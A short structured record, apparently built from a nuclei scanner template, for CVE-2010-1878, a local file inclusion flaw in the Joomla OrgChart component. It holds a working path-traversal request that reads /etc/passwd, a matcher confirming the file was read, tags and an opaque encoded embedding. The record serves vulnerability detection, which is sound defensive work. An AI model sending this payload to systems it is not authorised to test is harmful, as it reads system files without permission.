# Slot: 9495d6ffb3ba8eec
## Domain
security/nuclei/high

## Invariant
Joomla! Component OrgChart 1.0.0 - Local File Inclusion

## Context
tags: cve, cve2010, lfi, edb, packetstorm, joomla, blueflyingfish.no-ip, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1878.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_orgchart&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
8OL6/CXs/Aj5+A4BDQX6BPYQCAIP/Qj++A776QPG+vQABAYE9Pr4CPr99gDw4wwLEgMK4PoMAv0OEPsM/hXCHwgP8wD4BfQFERwTDQQN/Pry+/8DBw78ExL6/fga/90E//3vf+X7+P0QCAXzCAYH9APgC/b99v7+Bf0cCBMKAxEcGP8XBwT5APsJAwHv+vHy/xz8C/fn9xHqHQECAxD/B/rq/zP/2+0TCPj0Cwz6AQT7IP0JAf/3GPn18fn6BuzyBAAN//boCdE1CgQW2/UK8Qfw9/0QCeYF5hEdCPMJ6pUCBvvr8gEL9Q4YBvnU9AgW+O4L+/rvExgDOQkB7wQgA+r+9vMgCQwC/wHfCvMK/Afw+AD6ExPv+vb49RIF/uwJBQX8JgP3KgP1+g78+wYKAf0MCfQO7+wMCQb17/QWAaYFEwPyA/3s5AX3/gD28REDBhTz9Qc6FPYI9f75//IIGwcRBAf6Ae7qEOn7+/b28g8EDvz6AQUKB+jx/RP4/xbs

## Metadata
- source: marked
- severity: high
